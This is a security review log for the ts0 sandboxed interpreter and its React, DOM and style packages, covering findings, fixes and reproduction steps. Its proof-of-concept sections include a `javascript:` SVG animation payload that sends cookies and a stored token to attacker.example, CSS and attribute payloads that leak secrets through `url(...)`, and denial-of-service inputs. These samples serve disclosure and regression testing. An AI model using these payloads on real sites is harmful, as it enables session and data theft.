# ts0 security review

This document records each security review of ts0: what was tested, what was
found, what was fixed, and how to repeat the tests. Add an entry to the
[review log](#review-log) for every new review.

Every review so far was run by AI coding agents directed by the maintainer.
None is an external audit, and ts0 has not had one.

## Verdict

The December 11 review of `8b279a1` and its independent audit recorded
one conditional High, one conditional Medium, twelve Low findings and
three refutations. No guest reached a host object or prototype or ran code
outside the VM. See the [December 11 review log](#2026-12-11--cross-package-security-review).

The December 7 review of
`28470ea` found eight new issues and raised L8 to Medium. The VM isolation
checks held. A post-fix review verified those nine changes on rebuilt bundles.
The [December 8 follow-up](#2026-12-08--low-severity-follow-up) closes L1–L7.
See the [findings, coverage and exclusions](#2026-12-07--built-bundle-and-example-host-review).

### Earlier reviews

**Reviewed `18b0875` on 2026-12-06, and the rendering packages again at
`597ab55` on 2026-12-07.** The first review tested one claim directly:

> Subtle flaws at the host and guest boundary, such as prototype pollution or
> reference leaks, are historically easy to exploit in interpreters written
> from scratch, compared with real isolation through QuickJS in WASM or
> isolated VMs.

No test reached a host object, changed a host prototype, or returned a live
reference through the VM or the boundary. Guest source also cannot read the
page: 47 attempts to reach `document`, cookies, or storage read nothing. 45
ended in a compile or type error and 2 returned `undefined`.

The rendering layer did not hold as well. The second pass found that a host
registry which maps SVG animation tags to DOM elements let a guest run script
in the host page after one click (H3). It is the only finding that let a
guest run code in the host page, and it needed a specific registry.

Across both passes the reviews found **0 Critical · 3 High · 6 Medium ·
8 Low**. H1, H2, and M1 were fixed in pull request #56. H3 and M2 to M6 are
fixed in pull request #66. The follow-ups below fix L1–L8. A link the guest renders
can still name another site, and a click on it can carry data the view was
given. Pass a view only the data it should be able to show.

The comparison in the claim still holds in one respect. ts0 has one wall. A
WASM runtime or an isolate adds a second wall and can be stopped from outside.
A boundary bug in ts0 that no review has found would compromise the host
realm, and a guest that stalls cannot be preempted. Hosts that run mutually
hostile tenants should put compilation and execution in a worker or process
they can terminate. [Limitations](limitations.md#security-posture) says the
same.

## Scope and threat model

The attacker controls:

- guest source passed to `compile()` and to the React compile entry points
- call arguments and host import replies, as decoded data
- the text stream read by the React section parser
- serialized seed trees given to a catalog

The host controls grants, catalogs, DOM and style policies, drivers, React
components, and durable storage. Live JavaScript Proxies, forged host handles,
and mutated host prototypes are outside the boundary contract and were probed
only to confirm they fail closed.

Severity uses one rule per level.

| Level    | Rule                                                                                                                                                                             |
| -------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Critical | The guest gains authority it was not granted: a host object, a prototype, code execution, another tenant.                                                                        |
| High     | Untrusted input alone, under default limits and a correct host, blocks the host thread for seconds or crashes. Also a Critical impact that needs a plausible host configuration. |
| Medium   | The same impact under a plausible host configuration, or a bounded impact on what the host renders.                                                                              |
| Low      | Defence in depth, diagnostic hygiene, or inputs outside the documented contract.                                                                                                 |

## Findings

| ID  | Severity | Package | Finding                                                                                        | Status                           |
| --- | -------- | ------- | ---------------------------------------------------------------------------------------------- | -------------------------------- |
| H1  | High     | core    | String search charged less fuel than its worst-case native work                                | Fixed                            |
| H2  | High     | react   | The fence header pattern backtracked quadratically on one long line                            | Fixed                            |
| H3  | High     | react   | A tag registry entry let a guest run script in the host page                                   | Fixed                            |
| M1  | Medium   | core    | TSX `as T<` lookahead rescanned the same window for each assertion                             | Fixed                            |
| M2  | Medium   | react   | Suspension retries had no total bound                                                          | Fixed                            |
| M3  | Medium   | react   | An admitted intrinsic `style` object could inject CSS on the server and crash the client root  | Fixed                            |
| M4  | Medium   | dom     | The attribute blocklist missed naming, IDREF, and fetch-capable attributes                     | Fixed                            |
| M5  | Medium   | style   | The default policy admits viewport overlays, and values kept `{}`, `<>`, and `!`               | Values fixed, overlays by design |
| M6  | Medium   | react   | A string prop on a tag could make the browser request a URL the guest chose                    | Fixed                            |
| L1  | Low      | react   | A reused seed keeps the grants and limits it was compiled with                                 | Fixed                            |
| L2  | Low      | react   | Guest and data text enters repair feedback unescaped and unbounded                             | Fixed                            |
| L3  | Low      | core    | The binder can exceed the VM slot cap and report `INTERNAL_ERROR`                              | Fixed                            |
| L4  | Low      | core    | U+2028 and U+2029 end a line comment                                                           | Fixed                            |
| L5  | Low      | core    | A forged, deeply nested durable manifest raises a native `RangeError`                          | Fixed                            |
| L6  | Low      | dom     | Narrowing a slot grant does not clear what the slot already shows                              | Fixed                            |
| L7  | Low      | dom     | `text` is accepted on a `style` slot element                                                   | Fixed                            |
| L8  | Medium   | react   | A view that suspends on a new promise at every render in `Ts0View` renders again without bound | Fixed                            |

### December 11 findings

| ID  | Severity | Package      | Finding                                                                                       | Status                                                                                                                                                                                      |
| --- | -------- | ------------ | --------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| H1  | High     | dom          | A host forwarding events from a mixed-trust region can disclose keyboard and pointer payloads | Fixed where the library can decide: containment, self-only form-field characters and values, delegated cancellation. A host-only descendant outside a form field remains documented design. |
| M1  | Low      | dom          | A host running the guest from each resize callback can sustain turns at frame rate            | Re-graded from Medium. Documented design.                                                                                                                                                   |
| M2  | Low      | core         | Shared results cost less in the ledger than the tree consumed by the host                     | Re-graded from Medium. Fixed.                                                                                                                                                               |
| M3  | —        | react        | A mounted section stream retains the slot IDs and byte limit captured at its start            | Refuted. This behavior matches the stream contract.                                                                                                                                         |
| M4  | Medium   | example host | Hosted chat accepted requests without Origin and has one in-handler aggregate quota           | Conditional on deployment controls. Origin required. Per-client controls open.                                                                                                              |
| L1  | —        | core         | A durable resume takes its export and arguments from authoritative history                    | Refuted. The manifest records the call and resume restores it.                                                                                                                              |
| L2  | Low      | core         | Excess formatting can exceed the journal text limit while its compact form still fits         | Recovery documented and tested.                                                                                                                                                             |
| L3  | Low      | core         | Engine memory units vary in native byte cost                                                  | Documented.                                                                                                                                                                                 |
| L4  | Low      | core         | Scalar string conversion skipped the memory charge                                            | Fixed.                                                                                                                                                                                      |
| L5  | Low      | core         | A live Proxy can raise a native exception when boundary inspection throws                     | Observed outside the decoded-data contract.                                                                                                                                                 |
| L6  | —        | core         | Unknown compile fields use the limit error code                                               | Refuted. The code matches the compile-options contract.                                                                                                                                     |
| L7  | Low      | dom          | Guest names entered view and intent messages without bounds or escaping                       | Fixed. Structured paths retain their original segments.                                                                                                                                     |
| L8  | Low      | dom          | Two writers on the same node can clear each other's fields                                    | Exclusive writable ownership documented.                                                                                                                                                    |
| L9  | Low      | react        | Nullable or custom wrappers could admit a handler as ordinary prop data                       | Fixed. Optional handlers keep their existing behavior.                                                                                                                                      |
| L10 | Low      | style        | The default policy missed document-scoped names in new Webref entries                         | Fixed. Grammar tests and CI check added.                                                                                                                                                    |
| L11 | Low      | tooling      | The source checker missed forms of ambient authority in allowed files                         | Fixed.                                                                                                                                                                                      |
| L12 | Low      | tooling      | Inline import type expressions could bypass the layer rules                                   | Fixed. An exported type alias could expose the disallowed entry.                                                                                                                            |

### Fixed in pull request #56

#### H1 — String search charged less fuel than its worst-case native work

`includes`, `indexOf`, `lastIndexOf`, and `split` charged fuel for the sum of
the two lengths and then called the native method. Native substring search can
take time proportional to the product of the lengths. A 274-character guest
could hold the host thread for seconds inside one call while the fuel ledger
showed almost no work.

```js
import { compile } from "@ts0/core"

const program = compile(`export function main() {
  const a = "a".repeat(43000)
  const n = a.slice(0, 10799) + "b"
  let hits = 0
  for (const i of [${Array(40).fill(0).join(",")}]) {
    if (a.lastIndexOf(n) >= 0) { hits = hits + 1 }
  }
  return hits
}`)
const start = performance.now()
try {
  program.call("main", [])
} catch (error) {
  console.log(error.code, Math.round(performance.now() - start), "ms")
}
```

Every row ends in `FUEL_EXCEEDED`. The time is how long one call held the
thread first.

| Engine and limits     | Slowest call found           | Before  | After      |
| --------------------- | ---------------------------- | ------- | ---------- |
| Node 24.18.0, default | `lastIndexOf`, needle `a…ab` | 2.5 s   | 0.8 ms     |
| Node 24.18.0, hard    | `lastIndexOf`, needle `a…ab` | 200.8 s | 0.1 ms     |
| Chromium 159, default | `lastIndexOf`, needle `a…ab` | 3.0 s   | 0.1 ms     |
| Firefox 159, default  | `lastIndexOf`, needle `a…ab` | 2.4 s   | under 1 ms |
| WebKit 27.2, default  | `includes`, needle `aba…a`   | 2.8 s   | under 1 ms |

Measured on an Apple M4 Pro. The hard-limit row uses a 348,000-character
string, an 87,000-character needle, and 60 iterations. The slow input differs
by engine, so all four methods needed the fix. `indexOf` was slow with `aba…a`
in Chromium and WebKit and with `a…ab` in Firefox. `split` with `aba…a` ran
for 101 ms in WebKit before the memory limit stopped it.

**Fix.** Each of the four methods now charges fuel before the native call for
an upper bound on character comparisons: needle length × candidate positions.
The charge depends on the two lengths only, so it is the same in every engine.
A one-character needle costs what it did before. A longer needle costs more:
`includes` with a 10-character needle in a 100-character string went from 18
to 68 fuel, and filtering 500 rows of 40 characters by a 4-character query
went from 10,043 to 13,543. [Limitations](limitations.md#built-ins) records
this. The metering change advances the durable engine revision to 4, so a
journal written by revision 3 must finish on its original deployment.

Evidence: `packages/core/src/intrinsics.ts:148`,
`packages/core/test/runtime.test.ts:445`,
`packages/core/test/boundary.test.ts:1213`.

#### H2 — The fence header pattern backtracked quadratically on one long line

The React section parser matched each candidate fence line against this
pattern:

````text
/^[ \t]*```[ \t]*(?:tsx|jsx)(?:[ \t]+(.*))?$/i
````

On a line of spaces followed by a carriage return, the two whitespace runs can
split the spaces in every possible way before the match fails. One 65.5 KB
line took 4.3 s.

````js
import { parseTsxSections } from "@ts0/react"

const line = "```tsx" + " ".repeat(65500) + "\rx\n"
const start = performance.now()
for await (const event of parseTsxSections([line])) {
}
console.log(Math.round(performance.now() - start), "ms")
````

| Input                    | Before    | After      |
| ------------------------ | --------- | ---------- |
| One hostile 65.5 KB line | 4,280 ms  | under 1 ms |
| Three hostile lines      | 12,853 ms | under 1 ms |

The stream is model output, and a model can be steered by the content it
reads. The parser had a per-section byte cap, and the hostile line fits inside
it.

**Fix.** The pattern now matches only the anchored prefix. Plain string checks
read the rest of the line. Accepted and rejected headers are unchanged. The
other twelve patterns in `packages/react/src` were checked for the same
overlap, and none has it.

Evidence: `packages/react/src/stream.ts:25`,
`packages/react/src/stream.ts:37`, `packages/react/test/stream.test.ts:596`.

#### M1 — TSX `as T<` lookahead rescanned the same window for each assertion

With `jsx` enabled, the scanner decides whether `<` after `as T` opens type
arguments or a comparison by scanning up to 4,096 characters ahead. A source
made of many assertions repeated that scan for each one. A valid program at
the default source limit compiled in about one second, against 11 ms for a
plain program of the same size.

```js
import { compile } from "@ts0/core"

const source =
  "export function f(a,b){return [" + "a as b<a,".repeat(7277) + "a]}"
const start = performance.now()
compile(source, { jsx: true })
console.log(source.length, Math.round(performance.now() - start), "ms")
```

| Source                    | Before   | After |
| ------------------------- | -------- | ----- |
| 65,527 characters, `jsx`  | 1,056 ms | 21 ms |
| 262,132 characters, `jsx` | 4,217 ms | 56 ms |

**Fix.** A probe now records its decision for every `<` it walks, and later
assertions reuse those decisions. Total lookahead now grows with the source
length, not with the number of assertions.

One behaviour changed. When a probe runs out of its 4,096 characters, every
list still open inside it is read as a comparison. Before, an inner list was
judged by its own 4,096 characters. [Limitations](limitations.md#language)
records the rule.

Two differential runs compared the old and new scanner. The implementing
agent compared token streams for 206,317 sources and 1,442,649 single `<`
decisions and found no difference apart from the case above. The lead
compared compile results and return values for 320,000 generated sources:
260,000 without long padding were identical, and 37 of 60,000 with padding of
4,000 characters or more inside an open list differed. All 37 became
identical once the padding was removed.

Evidence: `packages/core/src/scan.ts:237`,
`packages/core/test/tsx.test.ts:13`.

### Fixed in pull request #66

#### H3 — A tag registry entry let a guest run script in the host page

The host registry maps each catalog component to a React component or to a
tag name. For a tag name, ts0 passes the admitted props to React DOM. The
catalog applied its tag checks, such as the URL scheme check, only when the
catalog name was lowercase, and those checks missed three cases.

**Observation, animation.** A host mapped `svg`, `a`, `set`, and `text` to
tags and declared `attributeName` and `to` as strings.

```tsx
export const View = () => (
  <svg width="40" height="40">
    <a href="#stay">
      <set
        attributeName="href"
        to="javascript:void(new Image().src='https://attacker.example/c?d='+document.cookie+localStorage.getItem('token'))"
        begin="0s"
      />
      <text x="2" y="20">
        Claim prize
      </text>
    </a>
  </svg>
)
```

The link's own `href` passed the URL check. The animation then set the unsafe
value. One click ran the script, which read the cookie and the stored token
and sent both to another origin. `animate` with `values` did the same. Both
ran in Chromium 159, Firefox 159, and WebKit 27.2.

**Observation, uppercase name.** With the catalog component `Link` and the
registry `{ Link: "a" }`, `href="javascript:…"` and `href="data:…"` were
admitted, and `{ Frame: "iframe" }` took a `data:` `src`. The lowercase `a`
refused the same values. React 19.3.1 replaces a `javascript:` URL itself.
React 18, which the package also supports, was not tested.

**Observation, `style` tag.** With `style` mapped to a tag and children
allowed, guest text became a stylesheet for the whole page. The rule
`html:has(input[name=csrf][value^=s3cr]) { background-image: url(…) }` told
another origin how a hidden host field began, in the three engines. No other
test read page content.

**Host condition.** The registry maps one of these to a tag name: an SVG
animation element with string props, an uppercase catalog name with a URL
prop, or `style`. No catalog in this repository does. A Content Security
Policy without inline script blocked the animation and stylesheet cases in
the three engines.

**Fix.** The tag checks now run in the renderer for every tag registry entry,
whatever the catalog name. An `attributeName` prop cannot name a URL, handler,
or style attribute. The registry cannot map a component to `script`, `style`,
`base`, `link`, or `meta`. Each refusal is a `CatalogError` during render, so
`Ts0View` shows its fallback.

Evidence: `packages/react/src/react-adapter.ts:93`,
`packages/react/src/catalog.ts:843`,
`packages/react/test/tag-registry.test.tsx`.

#### M2 — Suspension retries had no total bound

A view may suspend by calling a host import that throws a pending promise. The
resolver evaluates the view again each time the promise settles. Each
evaluation has its own fuel budget, and nothing bounded the number of
evaluations.

**Observation.** A guest that read `k` distinct keys from a correctly cached
host resource forced `k + 1` evaluations and about `k² / 2` host import calls.
With `k = 2000` that was 2,001 evaluations and 2,003,000 import calls in about
1.5 s. A host import that threw a new, already settled promise on every call
kept the loop on the microtask queue, so timers and the abort signal never
ran.

```tsx
import { loadUser } from "host"
const ids = (n: number) =>
  "x"
    .repeat(n)
    .split("")
    .map((c, i) => i)
export const View = () => (
  <Text>{ids(2000).map((i) => loadUser(i).name).length}</Text>
)
```

**Fix.** `SectionStream`, `streamTsxSections`, and `resolveDashboardSlots`
allow 64 suspensions per section. The next one fails the section with
`SUSPENSION_LIMIT`. The view above now stops after 65 evaluations, and an
import that throws a new settled promise on every call stops after 65 calls,
after which timers run again. At that revision `Ts0View` had no such limit.
The later review covers its fix under L8.

Evidence: `packages/react/src/compile-view.ts:330`.

#### M3 — An admitted intrinsic `style` object could inject CSS on the server and crash the client root

The catalog checks that an intrinsic `style` prop is an object. Its fields
follow the host's prop schema, and a field declared as `prop.string()` accepts
any text.

**Observation, server.** React's server renderer writes style values without
escaping `;`. A guest string closed its declaration and added its own.

```tsx
export const View = (d) => (
  <div
    style={{
      color:
        "red;position:fixed;inset:0;z-index:2147483647;background:#fff url(https://attacker.example/c?d=" +
        d.secret +
        ")",
    }}
  >
    Session expired
  </div>
)
```

`renderToStaticMarkup(renderTree(tree, registry))` produced
`<div style="color:red;position:fixed;inset:0;z-index:2147483647;background:#fff url(https://attacker.example/c?d=tok_123)">`.

**Observation, client.** The admitted `style` value is an object without a
prototype. React DOM called `styles.hasOwnProperty` on it and threw while
committing. The error was uncaught: the `Ts0View` fallback did not run, and
React removed the whole host root. Any object prop on a tag did the same, for
example an object given as `title`.

**Fix.** A tag registry entry takes only string, number, and boolean props.
The renderer refuses an object or array prop with `INVALID_PROP` before React
sees it, so `Ts0View` shows its fallback. A host that wants `style` registers
a component and maps it, for example with `@ts0/style`, as the
[style policy](style-policy.md) describes.

Evidence: `packages/react/src/react-adapter.ts:101`,
`packages/react/test/tag-registry.test.tsx`.

#### M4 — The attribute blocklist missed naming, IDREF, and fetch-capable attributes

`@ts0/dom` refuses a fixed set of attributes even when a slot schema lists
them. The set covered script and navigation sinks. It did not cover four
other groups, which a host could list in a slot schema as a free string.

| Group         | Attributes                                                                            | Observed in Chromium 159, Firefox 159, WebKit 27.2                       |
| ------------- | ------------------------------------------------------------------------------------- | ------------------------------------------------------------------------ |
| Naming        | `id`, `name`                                                                          | `window.appConfig` and `form.action` resolved to the guest's node        |
| IDREF         | `for`, `popovertarget`, `commandfor`                                                  | A guest label or button operated a host control outside its slot         |
| Fetch-capable | `poster`, `background`, `data`, SVG `fill`, `filter`, `mask`, `clip-path`, `marker-*` | The browser requested a guest-chosen URL that carried guest-visible data |
| Document      | `data` on an `object` element                                                         | A guest `data:` document ran its own script in an opaque origin          |

```js
// project() output of a guest, for a schema that lists `fill`, `id` and `for`
return {
  "dot:1": {
    attrs: {
      fill: "url(https://attacker.example/c?d=" + state.secret + "#g)",
      id: "appConfig",
    },
  },
  label: { attrs: { for: "host-delete" }, text: "Claim prize" },
}
```

**Fix.** The rule for free strings is inverted, so an attribute the list does
not know fails closed. A `"string"` spec is accepted only for `data-*`,
`aria-*` attributes that do not reference another element, `alt`, `label`,
`placeholder`, `role`, `title`, and `value`. Every other attribute needs an
enum, a number spec, or `"boolean"`, so the host owns each ID, reference,
class, and paint value. `data`, `poster`, and `background` are refused even
with an enum, like `src` and `href`.

Evidence: `packages/dom/src/policy.ts:49`, `packages/dom/src/policy.ts:169`.

#### M5 — The default style policy admits viewport overlays, and values kept `{}`, `<>`, and `!`

**Observation, values.** The value check blocked `;`, comments, escapes, and
`url(`, and it accepted these values:

| Input                                                                    | Output                     | Risk                                                     |
| ------------------------------------------------------------------------ | -------------------------- | -------------------------------------------------------- |
| `{ position: "fixed!important" }`                                        | `position:fixed!important` | Overrides host declarations                              |
| `{ color: "hover,:root:has(&) #csrf[value^=s3]{background-color:red}" }` | The same text              | A nested rule if the host writes the output in a sheet   |
| `{ fontFamily: '"><img src=x onerror="…">"' }`                           | The same text              | Markup if the host writes the attribute without escaping |

**Fix, values.** A value cannot contain `{`, `}`, `<`, `>`, or `!`, also
inside quotes. The three inputs above are refused with `UNSAFE_VALUE`. Quotes
stay allowed, because `font-family` and `grid-template-areas` need them. A
host must still set the result with `setAttribute` or a framework and not
join it into markup.

**Observation, overlays.** `styleAttribute` with the default policy accepted
`{ position: "fixed", top: 0, left: 0, width: "100vw", height: "100vh", zIndex: 2147483647 }`.
A guest whose style map reaches an element can cover the host page.

**By design, overlays.** The policy still admits these declarations. Removing
`position` and `z-index` would not stop an overlay: `transform`, `box-shadow`,
`outline`, and negative margins cover the page as well. The host contains the
painting instead, with one declaration on the element the guest renders into.
The table shows whether a red host button stayed visible. The three engines
gave the same result.

| Guest style map                                                                               | No containment | `overflow: hidden` | `position: relative; overflow: hidden` | `contain: paint` |
| --------------------------------------------------------------------------------------------- | -------------- | ------------------ | -------------------------------------- | ---------------- |
| `position: fixed` with viewport size                                                          | Covered        | Covered            | Covered                                | Visible          |
| `position: absolute` with viewport size                                                       | Covered        | Covered            | Visible                                | Visible          |
| `transform: scale(400)`, a 5,000 px `box-shadow` or `outline`, a negative margin with padding | Covered        | Visible            | Visible                                | Visible          |

A host policy written as a deny-list on values was bypassed by `FiXeD` and by
`var(--p)` with `--p: fixed`. A policy should allow-list values.

Evidence: `packages/style/src/values.ts:17`, `packages/style/src/style.ts:172`.

#### M6 — A string prop on a tag could make the browser request a URL the guest chose

A guest cannot read cookies, storage, or the page. It can see the data the
host passes to its view and what the user types into the view's own inputs.
This finding is about sending that data out. The tag checks stopped script.
They did not look for a URL inside a paint attribute, and a URL prop accepted
any `http` or `https` origin.

**Observation.** A host mapped SVG and media tags to tag names and declared
their props as strings. The view put a secret from its data into each prop.
A second origin logged what arrived. No Content Security Policy was set.

| Guest wrote                                                                                           | Chromium 159                                        | Firefox 159            | WebKit 27.2            |
| ----------------------------------------------------------------------------------------------------- | --------------------------------------------------- | ---------------------- | ---------------------- |
| `fill`, `stroke`, `clipPath`, or `markerEnd` with `url(…)`                                            | Request                                             | None                   | None                   |
| `mask` with `url(…)` or `image-set('…')`, `cursor` with `url(…)`                                      | Request                                             | Request                | Request                |
| `mask` with `-webkit-image-set('…')`, with a CSS escape such as `u\72l(…)`, or with `url(#m), url(…)` | Request                                             | Request                | Request                |
| `filter` with `url(…)`, `use` with a remote `href`                                                    | None                                                | None                   | None                   |
| `src` on `img`, `href` on SVG `image`, `poster` on `video`, `background` on `table`                   | Request                                             | Request                | Request                |
| `data` on `object`                                                                                    | Request, and the remote document ran its own script | The same               | The same               |
| `href` on `a`                                                                                         | Request on click                                    | Request on click       | Request on click       |
| `ping` on `a`                                                                                         | Request on click                                    | None                   | Request on click       |
| `srcSet`, or a `data:` or `javascript:` URL in `src` or `href`                                        | Refused by the catalog                              | Refused by the catalog | Refused by the catalog |
| `url(…)` inside `title` or `className`                                                                | None                                                | None                   | None                   |

```tsx
export const View = (d) => (
  <svg width="40" height="40">
    <rect
      width="40"
      height="40"
      mask={"url(https://attacker.example/c?d=" + d.secret + "#m)"}
    />
  </svg>
)
```

With the Content Security Policy this repository's site uses, which includes
`default-src 'self'; img-src 'self' data:; object-src 'none'`, no request left
the page in any engine, except the navigation when the user clicked an `a`.

At this revision a tag also took `id`, `name`, and `htmlFor` as free strings.
The later review tests them under F3. M4 describes the naming and reference effects of the same
attributes in `@ts0/dom`.

**Host condition.** The registry maps a tag that takes a paint or URL prop,
the catalog declares that prop with `prop.string()`, and the page has no
Content Security Policy that limits where requests go. No catalog in this
repository lists such a prop, and its site, workbench, and URL app set a
policy.

**Fix.** Two value rules now run in the tag checks, at validation for
lowercase names and in the renderer for every tag registry entry.

- A string prop may call only CSS functions on an allowlist of about 90 names:
  color, math, transform, filter, shape, gradient, easing, grid, and selector
  functions, `var()`, and `env()`. `url()` is allowed only with a fragment,
  such as `url(#grad)`, which names an element on the page and loads nothing.
  A backslash is refused, because a CSS escape can spell `url`. Text props
  such as `title`, `alt`, `value`, `aria-*`, and `data-*` are exempt.
- A URL prop takes only a relative URL. Only `href` on `a` and `area` can
  name another site, and the browser requests it on a click.

The allowlist refuses any function it does not name, so a resource-loading
function that CSS adds later is refused too. The scan is linear in the length
of the value. In the implementing agent's measurement, 200,000 characters took
under 4 ms.

**After the fix.** The lead ran 32 views on the fixed sources in the three
engines, without a Content Security Policy. ts0 refused every view in the table
above with `INVALID_PROP`, except `href` on `a`, which still sent its request
on click. Four views that use `url(#grad)`, `rgb()` and `hsl()`, a relative
`img` `src`, and a `mailto:` link rendered and sent nothing to the second
origin.

Evidence: `packages/react/src/catalog.ts:116`,
`packages/react/src/catalog.ts:939`,
`packages/react/test/tag-registry.test.tsx`.

## What held

| Attack class                           | What was tried                                                                                                                                                                                                | Result                                                                                                                                                 |
| -------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Reaching host objects from guest code  | 310 hand-written programs, now `security-corpus.test.ts`: `constructor` and `__proto__` chains, computed keys, import bindings used as values, callbacks, spread, destructuring, template and number coercion | 0 host objects, 0 changed prototypes, only `Ts0Error`                                                                                                  |
| The same, generated                    | 161,000 programs from a seeded generator biased toward dangerous names, coercions, and boundary shapes                                                                                                        | 0 host objects, 0 changed prototypes, only `Ts0Error`                                                                                                  |
| Hostile host data                      | Accessors, class instances, typed arrays, `JSON.parse` output with `__proto__` keys, cycles, sparse arrays, thenables, objects from another realm, host mutation during a call, a polluted host prototype     | 0 getter calls, each input rejected or copied as plain data                                                                                            |
| Host import conventions                | `this`, argument identity, return identity, re-entry, promise returns                                                                                                                                         | `this` is `undefined`, arguments are frozen copies                                                                                                     |
| Front end                              | 18.3 million generated or mutated sources through scan, parse, and bind, in one reviewer's run                                                                                                                | No crash and no error other than `Ts0Error`. It found M1 and L3.                                                                                       |
| Native stack                           | Deepest accepted nesting of expressions, values and calls                                                                                                                                                     | The guest used at most 9% of the native stack                                                                                                          |
| Durable and async                      | Tampered journals, replay with changed source, scope, or grants, replay of every journal prefix after a limit error                                                                                           | Refused with journal errors, apart from L5                                                                                                             |
| React catalog                          | Type confusion in props, action payloads, slot identifiers, URL props, seeds                                                                                                                                  | Rejected, apart from the findings above                                                                                                                |
| DOM policy                             | Prototype keys as slot names, extra view sections, writes to read-only slots, reads without a grant, a driver that throws during a flush                                                                      | Rejected, apart from the findings above                                                                                                                |
| Reading the page from guest source     | 47 expressions that name `document`, `localStorage`, `location`, `fetch`, `globalThis`, `this`, or reach `Function` through a constructor                                                                     | 0 values read and 0 requests. 45 ended in `UNKNOWN_IDENTIFIER`, `DISALLOWED_SYNTAX`, `DISALLOWED_METHOD`, or `TYPE_ERROR`, and 2 returned `undefined`. |
| Sending data out through rendered tags | 24 views that write to tags mapped by a host registry, in three engines, with and without a Content Security Policy, then 32 views on the fixed sources                                                       | Found H3 and M6. With the policy, or after the fixes, only a clicked link sent a request.                                                              |

The December 11 reviewers checked the streaming declaration prefix across
20,000 mutations. The settled offset never shrank. The hard-limit compile
fixture used 8,225 declarations with several JSX elements each across
262,112 characters. It took 60–67 ms, and the 65,536-character case took
11.1 ms. V8 heap measurements were 8.8 B per engine unit for arrays of
absent index values, 71.9 B for empty records, and 73.4 B for one-key records.

The new regressions check that a bound slot admits descendant keyboard and
pointer payloads and blanks outside payloads. A cancelable delegated turn
requires a host opt-in. The workbench listener filters targets. Disclosure
requires forwarding from a mixed-trust region. In the shared-node case,
an empty patch from writer B cleared a field writer A had just written.
A's distinct field survived, and a fresh A revision restored the cleared
field. Hosts must give writable slots exclusive nodes.

Scalar `String()` now charges its fresh string. A shared synchronous result
keeps its identity while the boundary charges its tree once, including before
durable result encoding. An async task result and an effect reply cross by
value, so a repeated reference there arrives as a separate copy. On the reviewed commit, depth 14 used 112 fuel and 145
memory units at default limits, with 49,151 tree occurrences and 98,301
serialized bytes. Depth 17 at hard limits used 133 fuel and 172 units, with
393,215 occurrences and 786,429 bytes. Depth 18 was refused during array
construction.

Of the 161,000 generated programs, 142,458 reached the VM and 1,031 returned
data. The rest ended in a guest error, most often `TYPE_ERROR` or
`DISALLOWED_METHOD`. The generator is better at exercising error paths than
long successful runs.

## Repeat the tests

Run a review against a clean copy of one commit, so local state cannot change
a result.

```sh
dir=$(mktemp -d /tmp/ts0-review.XXXXXXXX)
git archive HEAD | tar -xf - -C "$dir"
cd "$dir"
pnpm install --frozen-lockfile
pnpm build
```

### 1. Run the suites

```sh
pnpm lint:imports
pnpm typecheck
pnpm test
node --test scripts/*.test.mjs
pnpm --filter @ts0/style style:sync
git diff --exit-code -- packages/style/src/style-properties.ts
pnpm test:browser   # Chromium, Firefox, WebKit; needs `pnpm exec playwright install`
pnpm check:consumer
pnpm audit --json
```

The workspace tests cover event projection, delegated cancellation, handler
classification, hosted chat admission, and compact-history recovery at the
byte ceiling. The script tests exercise ambient references and import type
expressions in allowed files. CI checks the generated Webref lists for parity.
A grammar regression test also checks the denied CSS properties, since
regeneration alone can agree with a stale policy. Run the registry audit separately. CI does not run it.

### 2. Run the attack corpus and the fuzzer

The corpus and the generator are ordinary tests in `packages/core/test`.
They run with `pnpm test` and, through `pnpm test:browser`, in Chromium,
Firefox, and WebKit.

```sh
pnpm --filter @ts0/core exec vitest run test/security-corpus.test.ts

TS0_SECURITY_FUZZ_RUNS=23000 pnpm --filter @ts0/core exec vitest run \
  test/security-fuzz.test.ts --reporter=verbose --silent=false \
  --disableConsoleIntercept
```

- **Corpus.** 360 cases: the 310 guest programs and 50 hostile host inputs.
  Each case may only throw a `Ts0Error` or return frozen plain data, and the
  own keys of `Object.prototype`, `Array.prototype`, `Function.prototype`,
  and `String.prototype` must be unchanged afterwards. The host cases also
  run with objects from another realm.
- **Generator.** By default it runs 400 programs for each of seeds 1, 2, 3,
  11, 12, 13, and 14. `TS0_SECURITY_FUZZ_RUNS` sets the programs per seed and
  `TS0_SECURITY_FUZZ_SEEDS` takes a comma-separated list of seeds. The long
  run above is the 161,000 programs in [What held](#what-held) and takes about
  13 s. A failure prints the seed, the program index, the source, and the
  arguments.

The repository keeps the generator and its seeds, not its output. A seed
reproduces its programs exactly, so a new review should add seeds and
generator cases, not saved programs.

### 3. Time the three fixed findings

Paste a snippet from
[Fixed in pull request #56](#fixed-in-pull-request-56) into a `.mjs` file
inside the checkout and run it with `node`. Each one prints its elapsed time.
To see the old behaviour, do the same in a checkout of `18b0875`.

Check string search in a browser too, because the slow input differs by
engine. Bundle `packages/core/src/index.ts` with esbuild, load it in a page
through Playwright, and run the guest once for each method and each needle:
`a…ab`, `aba…a`, and `a…aba…a`.

### 4. Probe a new area

The 2026-12-06 review split the work by attack surface and gave each part to
a separate reviewer that could not see the others' conclusions. The same split
works for human reviewers.

| Area           | Files                                             | Questions to answer                                                                                       |
| -------------- | ------------------------------------------------- | --------------------------------------------------------------------------------------------------------- |
| Core front end | `scan.ts`, `parse.ts`, `bind.ts`, `task-front.ts` | Can a source make the compiler slow, crash, or accept something outside the subset?                       |
| Core runtime   | `vm.ts`, `value.ts`, `intrinsics.ts`, `budget.ts` | Can a guest reach a host object or do work that fuel and memory do not count?                             |
| Boundary       | `boundary.ts`, `task-driver.ts`, `journal-io.ts`  | Can host data run host code during conversion, or change after validation? Can a result alias host state? |
| React          | `packages/react/src`                              | Can a guest tree, a stream, or a seed reach a component with props the catalog did not admit?             |
| DOM and style  | `packages/dom/src`, `packages/style/src`          | Can an admitted patch run script, fetch a URL, or act outside its slot? Check in three browser engines.   |

Give each reviewer these rules:

1. Work read-only. Write proofs of concept outside the repository.
2. Import the built packages from `packages/*/dist`, so a proof exercises what
   ships.
3. Report a finding only with a script that reproduces it and its output.
4. State the host condition: what a correct host must do for the finding to
   apply.
5. Separate what was observed from what is inferred.

The lead then reruns every proof before recording it. A finding that only one
party has reproduced is marked as such.

### 5. Probe rendered output in a browser

